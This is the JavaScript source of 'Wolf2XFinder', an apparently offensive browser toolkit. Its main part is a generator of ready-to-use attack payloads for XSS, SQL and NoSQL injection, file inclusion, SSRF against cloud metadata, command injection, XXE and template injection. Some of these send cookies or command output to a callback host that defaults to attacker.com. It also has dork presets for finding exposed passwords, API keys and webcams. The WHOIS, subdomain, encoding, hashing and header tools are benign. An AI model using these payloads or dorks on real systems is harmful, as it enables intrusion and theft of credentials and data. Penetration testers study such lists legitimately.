/* ========================================================================
   Wolf2XFinder — Built-in browser security tools
   - Custom Payloads, WHOIS, Google Dorks, Subdomains, Encoder, Hash, Headers
   ======================================================================== */
(function () {
  'use strict';

  /* ---------- Tab switcher ---------- */
  const tabs = document.querySelectorAll('.tool-tab');
  const panels = document.querySelectorAll('.tool-panel');
  tabs.forEach(t => t.addEventListener('click', () => {
    tabs.forEach(x => x.classList.remove('active'));
    panels.forEach(p => p.classList.remove('active'));
    t.classList.add('active');
    const panel = document.getElementById('tool-' + t.dataset.tool);
    if (panel) panel.classList.add('active');
  }));

  function toast(msg, type) {
    if (window.showToast) return window.showToast(msg, type || 'info');
    console.log('[' + (type || 'info') + ']', msg);
  }

  function downloadText(filename, text) {
    const blob = new Blob([text], { type: 'text/plain;charset=utf-8' });
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    setTimeout(() => { URL.revokeObjectURL(a.href); a.remove(); }, 0);
  }

  function copyToClipboard(text) {
    if (navigator.clipboard && navigator.clipboard.writeText) {
      return navigator.clipboard.writeText(text);
    }
    const ta = document.createElement('textarea');
    ta.value = text; document.body.appendChild(ta); ta.select();
    document.execCommand('copy'); ta.remove();
    return Promise.resolve();
  }

  /* ====================================================================
     1) CUSTOM PAYLOADS
  ==================================================================== */
  const PAYLOADS = {
    xss: [
      "<script>alert(1)</script>",
      "<svg/onload=alert(1)>",
      "<img src=x onerror=alert(1)>",
      "<body onload=alert(1)>",
      "<iframe src=javascript:alert(1)>",
      "<a href='javascript:alert(1)'>x</a>",
      "<input autofocus onfocus=alert(1)>",
      "<details open ontoggle=alert(1)>",
      "<select autofocus onfocus=alert(1)>",
      "<textarea autofocus onfocus=alert(1)>",
      "<keygen autofocus onfocus=alert(1)>",
      "<video><source onerror=alert(1)>",
      "\"><script>alert(1)</script>",
      "';alert(1);//",
      "<script>fetch('//{CB}/?c='+document.cookie)</script>",
      "<svg><script>alert(1)</script></svg>",
      "<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><textarea><a title=\"</textarea><img src=x onerror=alert(1)>\">",
      "javascript:alert(1)",
      "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
      "<style>@import 'javascript:alert(1)';</style>"
    ],
    sqli: [
      "' OR '1'='1",
      "\" OR \"1\"=\"1",
      "' OR 1=1--",
      "admin'--",
      "admin' #",
      "admin'/*",
      "' OR 1=1#",
      "1' AND SLEEP(5)--",
      "1' UNION SELECT NULL--",
      "1' UNION SELECT NULL,NULL--",
      "1' UNION SELECT NULL,NULL,NULL--",
      "' UNION SELECT username,password FROM users--",
      "1; DROP TABLE users--",
      "1' AND 1=CONVERT(int,(SELECT @@version))--",
      "' OR EXISTS(SELECT * FROM users)--",
      "1' WAITFOR DELAY '0:0:5'--",
      "1)) OR SLEEP(5)#",
      "' OR (SELECT COUNT(*) FROM information_schema.tables)>0--",
      "' AND extractvalue(1,concat(0x7e,(SELECT version())))--",
      "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT version()),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"
    ],
    nosqli: [
      "{\"$ne\": null}",
      "{\"$gt\": \"\"}",
      "{\"$where\": \"sleep(5000)\"}",
      "{\"$regex\": \".*\"}",
      "{\"username\": {\"$ne\": null}, \"password\": {\"$ne\": null}}",
      "true, $where: '1 == 1'",
      "', $where: '1 == 1",
      "$where: '1 == 1'",
      "{\"username\":{\"$gt\":\"\"},\"password\":{\"$gt\":\"\"}}",
      "{\"$or\":[{},{\"a\":\"a\"}]}",
      "admin' || '1'=='1",
      "[$ne]=1",
      "username[$regex]=^a&password[$ne]=",
      "{\"$expr\":{\"$gt\":[{\"$strLenCP\":\"$password\"},0]}}"
    ],
    lfi: [
      "../../../etc/passwd",
      "../../../../etc/passwd",
      "../../../../../etc/passwd",
      "../../../../../../etc/passwd",
      "../../../etc/passwd%00",
      "....//....//....//etc/passwd",
      "..%2f..%2f..%2fetc%2fpasswd",
      "..%252f..%252f..%252fetc%252fpasswd",
      "/etc/passwd",
      "/proc/self/environ",
      "/proc/version",
      "/proc/cmdline",
      "C:\\Windows\\System32\\drivers\\etc\\hosts",
      "..\\..\\..\\windows\\win.ini",
      "php://filter/convert.base64-encode/resource=index.php",
      "php://input",
      "expect://id",
      "file:///etc/passwd",
      "/var/log/apache2/access.log",
      "/var/log/auth.log"
    ],
    rfi: [
      "http://{CB}/shell.txt",
      "https://{CB}/shell.txt",
      "//{CB}/shell.txt",
      "ftp://{CB}/shell.txt",
      "http://{CB}/shell.txt%00",
      "http://{CB}/shell.txt?",
      "http://{CB}/shell.txt#",
      "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==",
      "expect://id",
      "php://input"
    ],
    ssrf: [
      "http://127.0.0.1",
      "http://localhost",
      "http://0.0.0.0",
      "http://[::1]",
      "http://127.1",
      "http://2130706433/",
      "http://0x7f000001/",
      "http://0177.0.0.1/",
      "http://169.254.169.254/latest/meta-data/",
      "http://metadata.google.internal/computeMetadata/v1/",
      "http://169.254.169.254/metadata/v1/",
      "file:///etc/passwd",
      "dict://127.0.0.1:11211/",
      "gopher://127.0.0.1:6379/_INFO",
      "http://localhost:22",
      "http://localhost:3306",
      "http://localhost:6379",
      "http://localhost:9200/_cat/indices",
      "http://{CB}",
      "http://internal.{CB}"
    ],
    cmdi: [
      "; id",
      "| id",
      "& id",
      "&& id",
      "|| id",
      "`id`",
      "$(id)",
      "; ls -la",
      "| cat /etc/passwd",
      "; whoami",
      "$(whoami)",
      "& dir",
      "& type C:\\Windows\\win.ini",
      "; sleep 5",
      "| sleep 5",
      "$(sleep 5)",
      "`sleep 5`",
      "%0a id",
      "%0d%0aid",
      "; curl http://{CB}/?d=$(id|base64)",
      "; ping -c 4 {CB}"
    ],
    xxe: [
      "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
      "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://{CB}/x\">]><foo>&xxe;</foo>",
      "<?xml version=\"1.0\"?><!DOCTYPE data [<!ENTITY % file SYSTEM \"file:///etc/passwd\"><!ENTITY % dtd SYSTEM \"http://{CB}/evil.dtd\">%dtd;]><data>&send;</data>",
      "<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"php://filter/read=convert.base64-encode/resource=/etc/passwd\">]><foo>&xxe;</foo>",
      "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///c:/windows/win.ini\">]><foo>&xxe;</foo>"
    ],
    ssti: [
      "{{7*7}}",
      "${7*7}",
      "<%= 7*7 %>",
      "{{7*'7'}}",
      "{{config}}",
      "{{config.items()}}",
      "{{ ''.__class__.__mro__[1].__subclasses__() }}",
      "{{ ''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read() }}",
      "${T(java.lang.Runtime).getRuntime().exec('id')}",
      "#{ 7*7 }",
      "{{request['application']['__globals__']['__builtins__']['__import__']('os')['popen']('id')['read']()}}",
      "{%for x in ().__class__.__base__.__subclasses__()%}{%if 'warning' in x.__name__%}{{x()._module.__builtins__['__import__']('os').popen('id').read()}}{%endif%}{%endfor%}"
    ],
    redirect: [
      "//evil.com",
      "//{CB}",
      "/\\evil.com",
      "https://evil.com",
      "https:evil.com",
      "//google.com%2f@evil.com",
      "javascript://evil.com/%0aalert(1)",
      "data:text/html,<meta http-equiv=refresh content='0;url=https://evil.com'>",
      "////evil.com",
      "https://example.com.evil.com",
      "https://example.com@evil.com",
      "https://example.com#@evil.com"
    ],
    csrf: [
      "X-Requested-With: XMLHttpRequest",
      "Origin: null",
      "Origin: https://example.com",
      "Referer: https://example.com",
      "_csrf=",
      "csrf_token=",
      "authenticity_token=",
      "__RequestVerificationToken=",
      "Method override: _method=GET",
      "Method override: X-HTTP-Method-Override: GET",
      "Submit form via <iframe srcdoc=...>",
      "JSON content-type: application/json (no preflight if simple)"
    ]
  };

  function encodePayload(p, enc) {
    switch (enc) {
      case 'url':       return encodeURIComponent(p);
      case 'urldouble': return encodeURIComponent(encodeURIComponent(p));
      case 'html':      return p.replace(/[&<>"']/g, c => ({ '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;' }[c]));
      case 'base64':    try { return btoa(unescape(encodeURIComponent(p))); } catch(e){ return p; }
      case 'hex':       return Array.from(p).map(c => '\\x' + c.charCodeAt(0).toString(16).padStart(2,'0')).join('');
      default:          return p;
    }
  }

  const $ = id => document.getElementById(id);

  $('pl-generate').addEventListener('click', () => {
    const t = $('pl-type').value;
    const enc = $('pl-encoding').value;
    const cb = ($('pl-callback').value || 'attacker.com').trim();
    const list = (PAYLOADS[t] || []).map(p => encodePayload(p.replaceAll('{CB}', cb), enc));
    $('pl-output').value = list.join('\n');
    $('pl-stat').innerHTML = '<span class="ok">' + list.length + '</span> payloads generated for <span class="ok">' + t.toUpperCase() + '</span>';
    toast('Generated ' + list.length + ' payloads', 'success');
  });
  $('pl-copy').addEventListener('click', () => {
    if (!$('pl-output').value) return toast('Nothing to copy', 'warn');
    copyToClipboard($('pl-output').value).then(() => toast('Payloads copied', 'success'));
  });
  $('pl-download').addEventListener('click', () => {
    const v = $('pl-output').value;
    if (!v) return toast('Nothing to download', 'warn');
    const t = $('pl-type').value;
    downloadText('wolf2x_' + t + '_payloads.txt', v);
    toast('Download started', 'success');
  });
  $('pl-clear').addEventListener('click', () => { $('pl-output').value = ''; $('pl-stat').textContent = ''; });

  /* ====================================================================
     2) WHOIS LOOKUP (RDAP via public proxy)
  ==================================================================== */
  function escapeHtml(s) {
    return String(s).replace(/[&<>"']/g, c => ({ '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;' }[c]));
  }
  function fmtDate(d) { try { return new Date(d).toLocaleString(); } catch(e) { return d; } }

  async function rdapLookup(domain) {
    const url = 'https://rdap.org/domain/' + encodeURIComponent(domain);
    const proxy = 'https://api.allorigins.win/raw?url=' + encodeURIComponent(url);
    const r = await fetch(url, { redirect: 'follow' }).catch(() => null);
    if (r && r.ok) return r.json();
    const r2 = await fetch(proxy);
    if (!r2.ok) throw new Error('RDAP request failed: ' + r2.status);
    return r2.json();
  }

  $('who-go').addEventListener('click', async () => {
    const dom = ($('who-domain').value || '').trim().replace(/^https?:\/\//, '').split('/')[0];
    const out = $('who-result');
    if (!dom) return toast('Enter a domain', 'warn');
    out.innerHTML = '<span class="spinner"></span>Looking up <span class="key">' + escapeHtml(dom) + '</span>…';
    try {
      const j = await rdapLookup(dom);
      const ev = (j.events || []).reduce((a, e) => (a[e.eventAction] = e.eventDate, a), {});
      const ns = (j.nameservers || []).map(n => n.ldhName || n.unicodeName).filter(Boolean);
      const status = (j.status || []).join(', ');
      const reg = (j.entities || []).find(e => (e.roles || []).includes('registrar'));
      const regName = reg && reg.vcardArray && reg.vcardArray[1].find(v => v[0] === 'fn');
      let html = '';
      html += '<span class="key">Domain:</span>      ' + escapeHtml(j.ldhName || dom) + '\n';
      if (regName) html += '<span class="key">Registrar:</span>   ' + escapeHtml(regName[3]) + '\n';
      if (ev.registration)         html += '<span class="key">Created:</span>     ' + escapeHtml(fmtDate(ev.registration)) + '\n';
      if (ev.expiration)           html += '<span class="key">Expires:</span>     ' + escapeHtml(fmtDate(ev.expiration)) + '\n';
      if (ev['last changed'])      html += '<span class="key">Updated:</span>     ' + escapeHtml(fmtDate(ev['last changed'])) + '\n';
      if (status)                  html += '<span class="key">Status:</span>      ' + escapeHtml(status) + '\n';
      if (ns.length)               html += '<span class="key">Nameservers:</span>\n  ' + ns.map(escapeHtml).join('\n  ') + '\n';
      html += '\n<span class="muted">Data via RDAP (rdap.org).</span>';
      out.innerHTML = html;
    } catch (e) {
      out.innerHTML = '<span class="err">Lookup failed: ' + escapeHtml(e.message) +
        '</span>\nTry the external lookup button below, or check the domain spelling.';
      toast('WHOIS lookup failed', 'error');
    }
  });
  $('who-external').addEventListener('click', () => {
    const dom = ($('who-domain').value || '').trim();
    if (!dom) return toast('Enter a domain first', 'warn');
    window.open('https://www.whois.com/whois/' + encodeURIComponent(dom), '_blank', 'noopener');
  });
  $('who-clear').addEventListener('click', () => { $('who-result').innerHTML = ''; $('who-domain').value = ''; });

  /* ====================================================================
     3) GOOGLE DORKS
  ==================================================================== */
  const DORK_PRESETS = {
    login:      { intitle: 'login', inurl: 'admin' },
    indexof:    { intitle: '"index of /"' },
    env:        { filetype: 'env', intext: 'DB_PASSWORD' },
    config:     { filetype: 'conf', intext: 'password' },
    sqlerr:     { intext: '"sql syntax near"' },
    phpmyadmin: { inurl: 'phpmyadmin', intitle: 'phpMyAdmin' },
    git:        { inurl: '.git/config' },
    logs:       { filetype: 'log', intext: 'error' },
    backup:     { filetype: 'bak', intext: 'database' },
    passwords:  { intext: 'password', filetype: 'txt' },
    apikey:     { intext: '"api_key"', filetype: 'json' },
    cctv:       { intitle: '"webcamXP" | "live view / - axis"' },
    docs:       { filetype: 'pdf', intext: 'confidential' }
  };
  const dkInputs = ['dk-site','dk-intitle','dk-inurl','dk-intext','dk-filetype','dk-extra'];
  const opMap = { 'dk-site':'site', 'dk-intitle':'intitle', 'dk-inurl':'inurl', 'dk-intext':'intext', 'dk-filetype':'filetype' };
  function buildDork() {
    const parts = [];
    dkInputs.slice(0, 5).forEach(id => {
      const v = $(id).value.trim();
      if (v) parts.push(opMap[id] + ':' + (v.includes(' ') && !v.startsWith('"') ? '"' + v + '"' : v));
    });
    const extra = $('dk-extra').value.trim();
    if (extra) parts.push(extra);
    const dork = parts.join(' ');
    $('dork-preview').textContent = dork || '(empty — fill in a field above)';
    return dork;
  }
  dkInputs.forEach(id => $(id).addEventListener('input', buildDork));
  document.querySelectorAll('#dork-presets .preset-pill').forEach(b => b.addEventListener('click', () => {
    const p = DORK_PRESETS[b.dataset.preset] || {};
    Object.entries(opMap).forEach(([id, op]) => $(id).value = p[op] || '');
    $('dk-extra').value = '';
    buildDork();
  }));
  function openSearch(engine) {
    const d = buildDork();
    if (!d) return toast('Build a dork first', 'warn');
    const enc = encodeURIComponent(d);
    const urls = {
      google: 'https://www.google.com/search?q=' + enc,
      ddg:    'https://duckduckgo.com/?q=' + enc,
      bing:   'https://www.bing.com/search?q=' + enc,
      shodan: 'https://www.shodan.io/search?query=' + enc
    };
    window.open(urls[engine], '_blank', 'noopener');
  }
  $('dk-google').addEventListener('click', () => openSearch('google'));
  $('dk-ddg').addEventListener('click',    () => openSearch('ddg'));
  $('dk-bing').addEventListener('click',   () => openSearch('bing'));
  $('dk-shodan').addEventListener('click', () => openSearch('shodan'));
  $('dk-copy').addEventListener('click', () => {
    const d = buildDork();
    if (!d) return toast('Nothing to copy', 'warn');
    copyToClipboard(d).then(() => toast('Dork copied', 'success'));
  });
  $('dk-clear').addEventListener('click', () => {
    dkInputs.forEach(id => $(id).value = '');
    buildDork();
  });
  buildDork();

  /* ====================================================================
     4) SUBDOMAINS via crt.sh
  ==================================================================== */
  $('sub-go').addEventListener('click', async () => {
    const dom = ($('sub-domain').value || '').trim().replace(/^https?:\/\//, '').split('/')[0];
    const out = $('sub-result');
    if (!dom) return toast('Enter a domain', 'warn');
    out.innerHTML = '<span class="spinner"></span>Querying Certificate Transparency logs for <span class="key">' + escapeHtml(dom) + '</span>…';
    try {
      const url = 'https://crt.sh/?q=%25.' + encodeURIComponent(dom) + '&output=json';
      let r = await fetch(url).catch(() => null);
      let data;
      if (!r || !r.ok) {
        const proxied = 'https://api.allorigins.win/raw?url=' + encodeURIComponent(url);
        r = await fetch(proxied);
        if (!r.ok) throw new Error('crt.sh request failed: ' + r.status);
      }
      data = await r.json();
      const set = new Set();
      data.forEach(row => (row.name_value || '').split('\n').forEach(s => set.add(s.trim().toLowerCase())));
      const subs = [...set].filter(s => s && s.endsWith(dom.toLowerCase()) && !s.includes('*')).sort();
      if (!subs.length) {
        out.innerHTML = '<span class="muted">No subdomains found in CT logs.</span>';
      } else {
        out.innerHTML = '<span class="ok">Found ' + subs.length + ' unique subdomains</span>\n\n' + subs.map(escapeHtml).join('\n');
        out.dataset.list = subs.join('\n');
      }
    } catch (e) {
      out.innerHTML = '<span class="err">Lookup failed: ' + escapeHtml(e.message) + '</span>';
      toast('Subdomain lookup failed', 'error');
    }
  });
  $('sub-copy').addEventListener('click', () => {
    const list = $('sub-result').dataset.list || '';
    if (!list) return toast('Run a lookup first', 'warn');
    copyToClipboard(list).then(() => toast('Subdomains copied', 'success'));
  });
  $('sub-download').addEventListener('click', () => {
    const list = $('sub-result').dataset.list || '';
    if (!list) return toast('Run a lookup first', 'warn');
    const dom = ($('sub-domain').value || 'subdomains').trim();
    downloadText('subdomains_' + dom + '.txt', list);
  });
  $('sub-clear').addEventListener('click', () => { $('sub-result').innerHTML = ''; $('sub-result').dataset.list = ''; $('sub-domain').value = ''; });

  /* ====================================================================
     5) ENCODER / DECODER
  ==================================================================== */
  const encIn = $('enc-input'), encOut = $('enc-output');
  const ENC = {
    b64e:  s => { try { return btoa(unescape(encodeURIComponent(s))); } catch(e){ return 'Error: ' + e.message; } },
    b64d:  s => { try { return decodeURIComponent(escape(atob(s))); } catch(e){ return 'Error: ' + e.message; } },
    urle:  s => encodeURIComponent(s),
    urld:  s => { try { return decodeURIComponent(s); } catch(e){ return 'Error: ' + e.message; } },
    htmle: s => s.replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c])),
    htmld: s => { const t = document.createElement('textarea'); t.innerHTML = s; return t.value; },
    hexe:  s => Array.from(s).map(c => c.charCodeAt(0).toString(16).padStart(2,'0')).join(' '),
    hexd:  s => s.replace(/\\x/g,'').replace(/\s+/g,'').match(/.{1,2}/g)?.map(h => String.fromCharCode(parseInt(h,16))).join('') || '',
    reverse: s => Array.from(s).reverse().join(''),
    rot13:   s => s.replace(/[a-zA-Z]/g, c => String.fromCharCode((c <= 'Z' ? 90 : 122) >= (c.charCodeAt(0) + 13) ? c.charCodeAt(0) + 13 : c.charCodeAt(0) - 13)),
    clear:   () => ''
  };
  document.querySelectorAll('[data-enc]').forEach(b => b.addEventListener('click', () => {
    const op = b.dataset.enc;
    if (op === 'clear') { encIn.value = ''; encOut.value = ''; return; }
    encOut.value = ENC[op](encIn.value || '');
  }));

  /* ====================================================================
     6) HASH (SubtleCrypto)
  ==================================================================== */
  async function digest(algo, str) {
    const buf = new TextEncoder().encode(str);
    const h = await crypto.subtle.digest(algo, buf);
    return [...new Uint8Array(h)].map(b => b.toString(16).padStart(2,'0')).join('');
  }
  document.querySelectorAll('[data-hash]').forEach(b => b.addEventListener('click', async () => {
    const op = b.dataset.hash;
    const out = $('hash-result');
    if (op === 'clear') { out.innerHTML = ''; $('hash-input').value = ''; return; }
    const txt = $('hash-input').value || '';
    if (!txt) return toast('Enter text first', 'warn');
    try {
      if (op === 'all') {
        const algos = ['SHA-1','SHA-256','SHA-384','SHA-512'];
        const lines = await Promise.all(algos.map(async a => '<span class="key">' + a + ':</span> ' + escapeHtml(await digest(a, txt))));
        out.innerHTML = lines.join('\n');
      } else {
        out.innerHTML = '<span class="key">' + op + ':</span> ' + escapeHtml(await digest(op, txt));
      }
    } catch (e) {
      out.innerHTML = '<span class="err">Hash failed: ' + escapeHtml(e.message) + '</span>';
    }
  }));

  /* ====================================================================
     7) HTTP HEADERS
  ==================================================================== */
  $('hdr-go').addEventListener('click', async () => {
    let url = ($('hdr-url').value || '').trim();
    const out = $('hdr-result');
    if (!url) return toast('Enter a URL', 'warn');
    if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
    out.innerHTML = '<span class="spinner"></span>Inspecting <span class="key">' + escapeHtml(url) + '</span>…';
    try {
      // Try a CORS proxy that exposes headers
      const proxied = 'https://api.allorigins.win/raw?url=' + encodeURIComponent(url);
      const r = await fetch(proxied, { method: 'GET' });
      const lines = [];
      lines.push('<span class="key">Status:</span> ' + r.status + ' ' + escapeHtml(r.statusText));
      lines.push('<span class="key">Final URL:</span> <a href="' + escapeHtml(url) + '" target="_blank" rel="noopener">' + escapeHtml(url) + '</a>');
      lines.push('');
      lines.push('<span class="muted">— Response Headers (proxied) —</span>');
      r.headers.forEach((v, k) => lines.push('<span class="key">' + escapeHtml(k) + ':</span> ' + escapeHtml(v)));
      lines.push('');
      lines.push('<span class="muted">Note: browser limits expose only safe headers. For a full report, use SecurityHeaders.com.</span>');
      out.innerHTML = lines.join('\n');
    } catch (e) {
      out.innerHTML = '<span class="err">Inspection failed: ' + escapeHtml(e.message) + '</span>';
    }
  });
  $('hdr-securityheaders').addEventListener('click', () => {
    const url = ($('hdr-url').value || '').trim();
    if (!url) return toast('Enter a URL', 'warn');
    window.open('https://securityheaders.com/?q=' + encodeURIComponent(url) + '&followRedirects=on', '_blank', 'noopener');
  });
  $('hdr-clear').addEventListener('click', () => { $('hdr-result').innerHTML = ''; $('hdr-url').value = ''; });

})();
